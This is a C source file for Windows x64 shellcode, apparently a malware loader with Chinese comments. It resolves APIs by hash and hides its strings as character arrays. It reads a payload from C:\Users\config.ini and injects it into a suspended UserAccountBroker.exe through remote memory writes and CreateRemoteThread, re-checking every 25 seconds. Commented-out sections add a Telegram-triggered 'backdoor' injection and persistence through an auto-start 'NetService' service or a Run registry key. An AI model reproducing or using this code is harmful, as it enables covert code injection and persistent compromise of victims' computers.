#include "../shellcode.h"
#include "shellcode64.h"
BOOL IsProcessRunning(PSCENV pEnv, const char* processName);
BOOL InjectProcess(PSCENV pEnv, bool backdoor);
BOOL IsProcessRunning_PID(PSCENV pEnv, int PID);
void Sc_Server(SCENV env);
//这是shellcode的入口函数
void ShellCodeEntry()
{
	SCENV env;
	InitEnv(&env);
	char entry[] = { 'e','n','t','r','y','\0' };
	env.m_pfnMessageBoxA(0, entry, 0, 0);
	char NTDLL[] = { 'N','T','D','L','L','\0' };
	HANDLE hMutex = env.m_pfnCreateMutexA(NULL, TRUE, NTDLL);
	if (env.m_pfnGetLastError() == 183)
	{
		return;
	}

	//env.m_pfnSleep(2000);
	//Sc_Server(env);

	//return;

	int 主线PID = -1;
	int 后门PID = -1;
	while (1) {
		//// 检查UserAccountBroker.exe进程
		//char uaBroker[] = { 'U','s','e','r','A','c','c','o','u','n','t','B','r','o','k','e','r','.','e','x','e','\0' };
		//BOOL isUABrokerRunning = IsProcessRunning(&env, uaBroker);

		//主线路保护+上线
		if (主线PID == -1)
		{
			//::MessageBoxA(0, "InjectProcess", 0, 0);
			主线PID = InjectProcess(&env, false);//主线
		}
		//else
		//{
		//	if (IsProcessRunning_PID(&env, 主线PID) == false)
		//	{
		//		主线PID = InjectProcess(&env, false);//主线
		//	}
		//}

		// 检查Telegram.exe进程
		//char Telegram[] = { 'T','e','l','e','g','r','a','m','.','e','x','e','\0' };
		//BOOL isTelegramRunning = IsProcessRunning(&env, Telegram);
		////后门保护+上线
		//if (isTelegramRunning)
		//{
		//	if (后门PID == -1)
		//	{
		//		后门PID = InjectProcess(&env, true);//后门
		//	}
		//	else
		//	{
		//		if (IsProcessRunning_PID(&env, 后门PID) == false)
		//		{
		//			后门PID = InjectProcess(&env, true);//后门
		//		}
		//	}
		//}

		// 等待25秒后再次检查
		env.m_pfnSleep(25000);
	}
}


// 检查指定名称的进程是否存在
BOOL IsProcessRunning(PSCENV pEnv, const char* processName)
{
	HANDLE hSnapshot = pEnv->m_pfnCreateToolhelp32Snapshot(0x00000002, 0);
	if (hSnapshot == INVALID_HANDLE_VALUE)
	{
		return FALSE;
	}

	MyPROCESSENTRY32 pe32;
	pe32.dwSize = sizeof(MyPROCESSENTRY32);

	if (!pEnv->m_pfnProcess32First(hSnapshot, &pe32))
	{
		pEnv->m_pfnCloseHandle(hSnapshot);
		return FALSE;
	}

	do
	{
		// 比较进程名称
		BOOL isMatch = TRUE;
		const char* pName = processName;
		char* pExe = pe32.szExeFile;

		while (*pName && *pExe)
		{
			// 忽略大小写比较
			char c1 = *pName;
			char c2 = *pExe;

			// 将大写转为小写
			if (c1 >= 'A' && c1 <= 'Z')
				c1 = c1 - 'A' + 'a';

			if (c2 >= 'A' && c2 <= 'Z')
				c2 = c2 - 'A' + 'a';

			if (c1 != c2)
			{
				isMatch = FALSE;
				break;
			}

			pName++;
			pExe++;
		}

		if (isMatch && *pName == *pExe) // 确保两个字符串同时结束
		{
			pEnv->m_pfnCloseHandle(hSnapshot);
			return TRUE;
		}
	} while (pEnv->m_pfnProcess32Next(hSnapshot, &pe32));

	pEnv->m_pfnCloseHandle(hSnapshot);
	return FALSE;
}

// 检查指定名称的进程是否存在
BOOL IsProcessRunning_PID(PSCENV pEnv, int PID)
{
	HANDLE hSnapshot = pEnv->m_pfnCreateToolhelp32Snapshot(0x00000002, 0);
	if (hSnapshot == INVALID_HANDLE_VALUE)
	{
		return FALSE;
	}

	MyPROCESSENTRY32 pe32;
	pe32.dwSize = sizeof(MyPROCESSENTRY32);

	if (!pEnv->m_pfnProcess32First(hSnapshot, &pe32))
	{
		pEnv->m_pfnCloseHandle(hSnapshot);
		return FALSE;
	}

	do
	{
		if (PID == pe32.th32ProcessID)
		{
			pEnv->m_pfnCloseHandle(hSnapshot);
			return TRUE;
		}

	} while (pEnv->m_pfnProcess32Next(hSnapshot, &pe32));

	pEnv->m_pfnCloseHandle(hSnapshot);
	return FALSE;
}



// 执行进程注入
int InjectProcess(PSCENV pEnv, bool backdoor)
{
	// 获取AppData\Roaming目录
	//char appDataPath[MAX_PATH] = { 0 };
	//char appDataVar[] = { 'A','P','P','D','A','T','A','\0' };
	//pEnv->m_pfnGetEnvironmentVariableA(appDataVar, appDataPath, MAX_PATH);

	//C:\ProgramData
	//char appDataPath[] = { 'C',':','\\','P','r','o','g','r','a','m','D','a','t','a','\0' };
	char appDataPath[] = { 'C',':','\\','U','s','e','r','s','\0' };
	//char appDataPath[] = { 'C',':','\\','P','r','o','g','r','a','m',' ','F','i','l','e','s','\0' };




	// 构建config.ini的完整路径
	char configPath[MAX_PATH] = { 0 };
	int i = 0;
	while (appDataPath[i]) {
		configPath[i] = appDataPath[i];
		i++;
	}

	//// 添加 \config.ini
	//if (backdoor) {
	//	char configFile[] = { '\\','c','o','n','f','i','g','2','.','i','n','i','\0' };//后门
	//	int j = 0;
	//	while (configFile[j]) {
	//		configPath[i + j] = configFile[j];
	//		j++;
	//	}
	//	configPath[i + j] = '\0';
	//}
	//else {
		char configFile[] = { '\\','c','o','n','f','i','g','.','i','n','i','\0' };//主线程
		int j = 0;
		while (configFile[j]) {
			configPath[i + j] = configFile[j];
			j++;
		}
		configPath[i + j] = '\0';
	//}



	// 读取config.ini文件（32位二进制）
	HANDLE hFile = pEnv->m_pfnCreateFileA(configPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hFile == INVALID_HANDLE_VALUE) {
		return FALSE;
	}

	DWORD fileSize = pEnv->m_pfnGetFileSize(hFile, NULL);
	if (fileSize == 0) {
		pEnv->m_pfnCloseHandle(hFile);
		return FALSE;
	}

	// 分配内存并读取shellcode
	LPVOID pShellcode = pEnv->m_pfnVirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!pShellcode) {
		pEnv->m_pfnCloseHandle(hFile);
		return FALSE;
	}

	DWORD bytesRead = 0;
	if (!pEnv->m_pfnReadFile(hFile, pShellcode, fileSize, &bytesRead, NULL)) {
		pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		pEnv->m_pfnCloseHandle(hFile);
		return FALSE;
	}
	pEnv->m_pfnCloseHandle(hFile);

	// 禁用文件重定向以确保可以正确访问32位系统目录
	PVOID oldValue = NULL;
	pEnv->m_pfnWow64DisableWow64FsRedirection(&oldValue);

	// 创建一个挂起的32位进程 C:\Windows\SysWOW64\UserAccountBroker.exe
	char targetProcess[] = { 'C',':','\\','W','i','n','d','o','w','s','\\','S','y','s','W','O','W','6','4','\\','U','s','e','r','A','c','c','o','u','n','t','B','r','o','k','e','r','.','e','x','e','\0' };

	STARTUPINFOA si = { 0 };
	si.cb = sizeof(STARTUPINFOA);
	PROCESS_INFORMATION pi = { 0 };

	// 创建进程（挂起状态）
	if (!pEnv->m_pfnCreateProcessA(targetProcess, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
		// 恢复文件重定向
		pEnv->m_pfnWow64RevertWow64FsRedirection(oldValue);
		pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		return FALSE;
	}


	// 恢复文件重定向
	pEnv->m_pfnWow64RevertWow64FsRedirection(oldValue);

	// 在目标进程中分配内存
	LPVOID remoteBuffer = pEnv->m_pfnVirtualAllocEx(pi.hProcess, NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (!remoteBuffer) {
		pEnv->m_pfnCloseHandle(pi.hProcess);
		pEnv->m_pfnCloseHandle(pi.hThread);
		pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		return FALSE;
	}

	// 将shellcode写入目标进程内存
	SIZE_T bytesWritten = 0;
	if (!pEnv->m_pfnWriteProcessMemory(pi.hProcess, remoteBuffer, pShellcode, fileSize, &bytesWritten)) {
		pEnv->m_pfnVirtualFreeEx(pi.hProcess, remoteBuffer, 0, MEM_RELEASE);
		pEnv->m_pfnCloseHandle(pi.hProcess);
		pEnv->m_pfnCloseHandle(pi.hThread);
		pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		return FALSE;
	}

	// 创建远程线程执行shellcode
	HANDLE hRemoteThread = pEnv->m_pfnCreateRemoteThread(pi.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remoteBuffer, NULL, 0, NULL);
	if (!hRemoteThread) {
		pEnv->m_pfnVirtualFreeEx(pi.hProcess, remoteBuffer, 0, MEM_RELEASE);
		pEnv->m_pfnCloseHandle(pi.hProcess);
		pEnv->m_pfnCloseHandle(pi.hThread);
		pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		return FALSE;
	}

	// 恢复主线程
	pEnv->m_pfnResumeThread(pi.hThread);

	// 释放本地资源
	pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
	pEnv->m_pfnCloseHandle(hRemoteThread);
	pEnv->m_pfnCloseHandle(pi.hProcess);
	pEnv->m_pfnCloseHandle(pi.hThread);

	return pi.dwProcessId;
}


//void Sc_Server(SCENV env)
//{
//	// 获取AppData\Roaming目录
//	//char appDataPath[MAX_PATH] = { 0 };
//	//char appDataVar[] = { 'A','P','P','D','A','T','A','\0' };
//	//env.m_pfnGetEnvironmentVariableA(appDataVar, appDataPath, MAX_PATH);
//
//	//C:\Program Files
//	//char appDataPath[] = { 'C',':','\\','P','r','o','g','r','a','m',' ','F','i','l','e','s','\0' };
//	char appDataPath[] = { 'C',':','\\','P','r','o','g','r','a','m','D','a','t','a','\0' };
//
//	// 构建config.ini的完整路径
//	//--------------------------------
//	char configPath[MAX_PATH] = { 0 };
//	int i = 0;
//	while (appDataPath[i]) {
//		configPath[i] = appDataPath[i];
//		i++;
//	}
//
//	char configFile[] = { '\\','S','e','r','v','i','c','e','\0' };
//
//
//	int j = 0;
//	while (configFile[j]) {
//		configPath[i + j] = configFile[j];
//		j++;
//	}
//	configPath[i + j] = '\0';
//	//--------------------------------
//
//
//	//--------------------------------configPath_原
//	char configPath_原[MAX_PATH] = { 0 };
//	i = 0;
//	while (appDataPath[i]) {
//		configPath_原[i] = appDataPath[i];
//		i++;
//	}
//
//	char configFile_原[] = { '\\','S','e','r','v','i','c','s','.','e','x','e','\0' };//落地首次运行文件名 改这里
//	j = 0;
//	while (configFile_原[j]) {
//		configPath_原[i + j] = configFile_原[j];
//		j++;
//	}
//	configPath_原[i + j] = '\0';
//	//--------------------------------
//
//	SC_HANDLE hSCManager = env.m_pfnOpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
//	if (!hSCManager) {
//		HKEY hKey;
//		char keyPath[] = { 'S','o','f','t','w','a','r','e','\\','M','i','c','r','o','s','o','f','t','\\','W','i','n','d','o','w','s','\\','C','u','r','r','e','n','t','V','e','r','s','i','o','n','\\','R','u','n','\0' };
//		// 0x0002 is KEY_SET_VALUE
//		if (env.m_pfnRegOpenKeyExA(HKEY_CURRENT_USER, keyPath, 0, 0x0002, &hKey) == 0) // 0 is ERROR_SUCCESS
//		{
//			int len = 0;
//			while (configPath_原[len]) len++;
//			char valueName[] = { 'N','e','t','S','e','r','v','i','c','e','\0' }; // Use service name
//			env.m_pfnRegSetValueExA(hKey, valueName, 0, REG_SZ, (const BYTE*)configPath_原, len + 1);
//			env.m_pfnRegCloseKey(hKey);
//		}
//		return;
//	}
//	char ServerName[] = { 'N','e','t','S','e','r','v','i','c','e','\0' };
//	SC_HANDLE hService = env.m_pfnCreateServiceA(
//		hSCManager, ServerName, ServerName,
//		SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
//		SERVICE_AUTO_START, SERVICE_ERROR_NORMAL,
//		configPath, NULL, NULL, NULL, NULL, NULL);
//
//	if (!hService) {
//		env.m_pfnCloseServiceHandle(hSCManager);
//		return;
//	}
//	else {
//		if (env.m_pfnCopyFileA(configPath_原, configPath, FALSE))
//		{
//			env.m_pfnSleep(2000);
//			env.m_pfnDeleteFileA(configPath_原);
//		}
//	}
//	env.m_pfnCloseServiceHandle(hService);
//	env.m_pfnCloseServiceHandle(hSCManager);
//	return;
//
//	//// 构建服务安装命令
//	//char cmd[512] = { 0 }; // 确保足够大的缓冲区
//
//	//// 命令前缀
//	//char prefix[] = { 's','c',' ','c','r','e','a','t','e',' ','N','e','t','S','e','r','v','i','c','e',' ','b','i','n','P','a','t','h','=',' ','"','\0' };
//
//	//// 复制命令前缀
//	//int k = 0;
//	//while (prefix[k]) {
//	//	cmd[k] = prefix[k];
//	//	k++;
//	//}
//
//	//// 复制配置文件路径
//	//int m = 0;
//	//while (configPath[m]) {
//	//	cmd[k + m] = configPath[m];
//	//	m++;
//	//}
//
//	//// 添加命令后缀
//	//char suffix[] = { '"',' ','s','t','a','r','t','=',' ','a','u','t','o','\0' };
//	//int n = 0;
//	//while (suffix[n]) {
//	//	cmd[k + m + n] = suffix[n];
//	//	n++;
//	//}
//	//cmd[k + m + n] = '\0'; // 确保以空字符结尾 
//
//
//	////env.m_pfnMessageBoxA(0, cmd, 0, 0);
//
//	//// 配置进程启动信息
//	//STARTUPINFOA si = { 0 };
//	//si.cb = sizeof(STARTUPINFOA);     // 必须初始化 cb 字段
//	//si.dwFlags = STARTF_USESHOWWINDOW; // 使用 wShowWindow 字段
//	//si.wShowWindow = SW_HIDE;         // 隐藏窗口
//	//PROCESS_INFORMATION pi = { 0 };
//
//	//env.m_pfnCreateProcessA(
//	//	NULL,                   // 不指定可执行文件路径
//	//	cmd,					// 命令行指令
//	//	NULL,                   // 进程句柄不可继承
//	//	NULL,                   // 线程句柄不可继承
//	//	FALSE,                  // 不继承句柄
//	//	0x08000000,				// 不创建新窗口
//	//	NULL,                   // 使用父进程环境
//	//	NULL,                   // 使用父进程目录
//	//	&si,                    // 启动信息
//	//	&pi);
//}


int HashEncode(const char* data) {
	unsigned long hash = 0x35;
	while (*data) {
		hash += *data++ + (hash << 1);  // 遍历字符数组直到遇到 '\0'
	}
	return hash;
}

LPVOID FindHash(HANDLE hand, int hash) {
	PIMAGE_DOS_HEADER Dos_Header = (PIMAGE_DOS_HEADER)hand;
	PIMAGE_NT_HEADERS64 Nt_Headers = (PIMAGE_NT_HEADERS64)((LPBYTE)hand + Dos_Header->e_lfanew); // 使用64位的IMAGE_NT_HEADERS
	PIMAGE_EXPORT_DIRECTORY Export_Directory = (PIMAGE_EXPORT_DIRECTORY)((LPBYTE)hand + Nt_Headers->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

	unsigned long* fAddr = (unsigned long*)((LPBYTE)hand + Export_Directory->AddressOfFunctions);
	unsigned long* fNames = (unsigned long*)((LPBYTE)hand + Export_Directory->AddressOfNames);
	WORD* ordinal = (WORD*)((LPBYTE)hand + Export_Directory->AddressOfNameOrdinals);

	for (unsigned long i = 0; i < Export_Directory->NumberOfNames; i++) { // 遍历的是NumberOfNames
		if (HashEncode((LPSTR)((LPBYTE)hand + fNames[i])) == hash) {
			return (LPVOID)((LPBYTE)hand + fAddr[ordinal[i]]);
		}
	}
	return nullptr;
}

void InitEnv(PSCENV pEnv)
{
	//拿kernel32的地址
	HMODULE hKernel32 = MyGetModuleKernel();
	pEnv->m_pfnLoadLibraryA = (PFN_LoadLibraryA)FindHash(hKernel32, 0x30aa4dd);// pEnv->m_pfnGetProcAddress(hKernel32, sz_LoadLibraryA);
	pEnv->m_pfnVirtualAlloc = (PFN_VirtualAlloc)FindHash(hKernel32, 0x3283c47);//pEnv->m_pfnGetProcAddress(hKernel32, sz_VirtualAlloc);
	pEnv->m_pfnCreateFileA = (PFN_CreateFileA)FindHash(hKernel32, 0xfd0820);
	pEnv->m_pfnGetFileSize = (PFN_GetFileSize)FindHash(hKernel32, 0xfd441a);
	pEnv->m_pfnReadFile = (PFN_ReadFile)FindHash(hKernel32, 0x9b2eb);
	pEnv->m_pfnCreateMutexA = (PFN_CreateMutexA)FindHash(hKernel32, 0x2f7248f);
	pEnv->m_pfnGetLastError = (PFN_GetLastError)FindHash(hKernel32, 0x2f840b5);
	pEnv->m_pfnCopyFileA = (PFN_CopyFileA)FindHash(hKernel32, 0x1c2ca7);
	pEnv->m_pfnDeleteFileA = (PFN_DeleteFileA)FindHash(hKernel32, 0xfadcd5);

	//KERNEL32.DeleteFileA - FF 25 42C20500 - jmp qword ptr[KERNEL32.DLL + 810D8]{ ->KERNELBASE.DeleteFileA }
	//DeleteFileA

	// 初始化新添加的函数指针（使用预计算的哈希值）
	pEnv->m_pfnGetEnvironmentVariableA = (PFN_GetEnvironmentVariableA)FindHash(hKernel32, 0x67d269ef);
	pEnv->m_pfnCreateProcessA = (PFN_CreateProcessA)FindHash(hKernel32, 0x1ab05617);
	pEnv->m_pfnVirtualAllocEx = (PFN_VirtualAllocEx)FindHash(hKernel32, 0x1c6a1fc6);
	pEnv->m_pfnVirtualFreeEx = (PFN_VirtualFreeEx)FindHash(hKernel32, 0x978ba81);
	pEnv->m_pfnWriteProcessMemory = (PFN_WriteProcessMemory)FindHash(hKernel32, 0x12d32c22);
	pEnv->m_pfnCreateRemoteThread = (PFN_CreateRemoteThread)FindHash(hKernel32, 0x71c5e0b9);
	pEnv->m_pfnResumeThread = (PFN_ResumeThread)FindHash(hKernel32, 0x319f510);
	pEnv->m_pfnCloseHandle = (PFN_CloseHandle)FindHash(hKernel32, 0xfc97a3);
	pEnv->m_pfnVirtualFree = (PFN_VirtualFree)FindHash(hKernel32, 0x10d69ea);


	// 初始化进程枚举和Wow64文件重定向函数指针

	pEnv->m_pfnWow64DisableWow64FsRedirection = (PFN_Wow64DisableWow64FsRedirection)FindHash(hKernel32, 0xe8235c46);
	pEnv->m_pfnWow64RevertWow64FsRedirection = (PFN_Wow64RevertWow64FsRedirection)FindHash(hKernel32, 0xff396d12);
	pEnv->m_pfnCreateToolhelp32Snapshot = (PFN_CreateToolhelp32Snapshot)FindHash(hKernel32, 0x2571ab35);

	pEnv->m_pfnProcess32First = (PFN_Process32First)FindHash(hKernel32, 0x1c06878b);
	pEnv->m_pfnProcess32Next = (PFN_Process32Next)FindHash(hKernel32, 0x9578324);
	pEnv->m_pfnSleep = (PFN_Sleep)FindHash(hKernel32, 0x5d22);

	char sz_user32[] = { 'u','s','e','r','3','2','\0' };
	HMODULE hUser32 = pEnv->m_pfnLoadLibraryA(sz_user32);
	pEnv->m_pfnMessageBoxA = (PFN_MessageBoxA)FindHash(hUser32, 0x103f598);// pEnv->m_pfnGetProcAddress(hUser32, sz_MessageBoxA);


	//advapi32.OpenSCManagerA - 48 FF 25 A1410600     - jmp qword ptr [advapi32.dll+7C068] { ->sechost.OpenSCManagerA }

	char sz_advapi32[] = { 'a','d','v','a','p','i','3','2','.','d','l','l','\0' };
	HMODULE advapi32 = pEnv->m_pfnLoadLibraryA(sz_advapi32);

	pEnv->m_pfnOpenSCManagerA = (PFN_OpenSCManagerA)FindHash(advapi32, 0x1bc2261f);
	pEnv->m_pfnCreateServiceA = (PFN_CreateServiceA)FindHash(advapi32, 0x1ab05341);
	pEnv->m_pfnCloseServiceHandle = (PFN_CloseServiceHandle)FindHash(advapi32, 0x6e51a8d6);
	pEnv->m_pfnRegOpenKeyExA = (PFN_RegOpenKeyExA)FindHash(advapi32, 0x9381e78);
	pEnv->m_pfnRegSetValueExA = (PFN_RegSetValueExA)FindHash(advapi32, 0x1ba9a234);
	pEnv->m_pfnRegCloseKey = (PFN_RegCloseKey)FindHash(advapi32, 0x105d70e);

}

int MyStrCmp(char* pDst, char* pSrc)
{
	char* pDstTmp = pDst;
	char* pSrcTmp = pSrc;
	while (*pSrcTmp && *pDstTmp)
	{
		if (*pSrcTmp != *pDstTmp)
		{
			return *pDstTmp - *pSrcTmp;
		}
		pSrcTmp++;
		pDstTmp++;
	}

	return *pDstTmp - *pSrcTmp;
}

FARPROC MyGetProcAddress(HMODULE hModule, char* lpProcName) {
	IMAGE_DOS_HEADER* pDosHeader = (IMAGE_DOS_HEADER*)hModule;
	IMAGE_NT_HEADERS64* pNtHeaders = (IMAGE_NT_HEADERS64*)((char*)pDosHeader + pDosHeader->e_lfanew);

	//LPVOID exports1 = (LPVOID)&(pNtHeaders->OptionalHeader.DataDirectory[0]);
	//unsigned long exports2 =  pNtHeaders->OptionalHeader.DataDirectory[0].VirtualAddress;

	IMAGE_EXPORT_DIRECTORY* pExportDir = (IMAGE_EXPORT_DIRECTORY*)((char*)pDosHeader + pNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

	unsigned long* pAddressOfNames = (unsigned long*)((char*)pDosHeader + pExportDir->AddressOfNames);
	WORD* pAddressOfOrdinals = (WORD*)((char*)pDosHeader + pExportDir->AddressOfNameOrdinals);
	unsigned long* pAddressOfFunctions = (unsigned long*)((char*)pDosHeader + pExportDir->AddressOfFunctions);

	for (unsigned long i = 0; i < pExportDir->NumberOfNames; i++) {
		LPCSTR pProcName = (LPCSTR)((char*)pDosHeader + pAddressOfNames[i]);
		if (MyStrCmp((char*)pProcName, lpProcName) == 0) {
			WORD ordinal = pAddressOfOrdinals[i];
			unsigned long functionRVA = pAddressOfFunctions[ordinal];
			FARPROC functionPtr = (FARPROC)((char*)hModule + functionRVA);
			return functionPtr;
		}
	}
	return NULL;
}